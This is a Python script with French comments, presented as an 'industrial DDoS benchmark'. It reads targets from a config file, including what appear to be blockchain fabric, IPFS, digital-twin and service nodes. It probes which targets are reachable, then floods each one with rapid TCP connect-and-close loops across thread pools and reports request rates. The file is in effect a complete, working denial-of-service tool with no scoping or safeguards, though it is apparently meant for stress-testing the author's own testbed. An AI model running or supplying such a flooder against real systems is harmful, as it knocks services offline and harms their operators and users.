import json
import time
import socket
import threading
from concurrent.futures import ThreadPoolExecutor

class DDoSBenchmark:
    def __init__(self, config_file):
        with open(config_file, 'r') as f:
            self.config = json.load(f)
        
        self.running = False
        self.results = []
    
    def test_target(self, target):
        """Teste une cible unique"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(2)
            result = sock.connect_ex((target['ip'], target['port']))
            sock.close()
            return result == 0
        except:
            return False
    
    def attack_target(self, target, duration):
        """Attaque une cible pendant la durée spécifiée"""
        print(f"  🎯 Attaque {target['name']} ({target['ip']}:{target['port']})")
        start_time = time.time()
        request_count = 0
        
        while time.time() - start_time < duration and self.running:
            try:
                # Créer une connexion et la fermer immédiatement (DDoS basique)
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(1)
                sock.connect((target['ip'], target['port']))
                sock.close()
                request_count += 1
            except:
                pass
        
        return {"target": target['name'], "requests": request_count}
    
    def run_scenario(self, scenario_name):
        """Exécute un scénario d'attaque"""
        print(f"\n🚀 Démarrage du scénario: {scenario_name}")
        
        scenario = next(s for s in self.config['attack_scenarios'] if s['name'] == scenario_name)
        
        # Préparer les cibles
        targets = []
        for target_type in scenario['targets']:
            targets.extend(self.config['targets'][target_type])
        
        print(f"   Nombre de cibles: {len(targets)}")
        print(f"   Durée: {scenario['duration']} secondes")
        
        # Démarrer les attaques
        self.running = True
        results = []
        
        with ThreadPoolExecutor(max_workers=scenario['intensity']) as executor:
            futures = []
            for target in targets:
                future = executor.submit(self.attack_target, target, scenario['duration'])
                futures.append(future)
            
            # Attendre la fin
            time.sleep(scenario['duration'])
            self.running = False
            
            # Collecter les résultats
            for future in futures:
                results.append(future.result())
        
        # Afficher les résultats
        total_requests = sum(r['requests'] for r in results)
        print(f"\n📊 Résultats du scénario {scenario_name}:")
        print(f"   Total requêtes: {total_requests}")
        print(f"   Requêtes par seconde: {total_requests / scenario['duration']:.1f}")
        
        return results
    
    def run_all_scenarios(self):
        """Exécute tous les scénarios"""
        print("="*60)
        print("BENCHMARK DDoS INDUSTRIEL")
        print("="*60)
        
        # Test initial de connectivité
        print("\n🔍 Test de connectivité initial...")
        all_targets = []
        for category in ['fabric', 'ipfs', 'digital_twins', 'services']:
            all_targets.extend(self.config['targets'][category])
        
        accessible = 0
        for target in all_targets:
            if self.test_target(target):
                accessible += 1
        
        print(f"   {accessible}/{len(all_targets)} cibles accessibles")
        
        # Exécuter les scénarios
        for scenario in self.config['attack_scenarios']:
            self.run_scenario(scenario['name'])
            time.sleep(10)  # Pause entre les scénarios
        
        print("\n✅ Benchmark terminé!")

if __name__ == "__main__":
    benchmark = DDoSBenchmark('/app/benchmark_config.json')
    benchmark.run_all_scenarios()
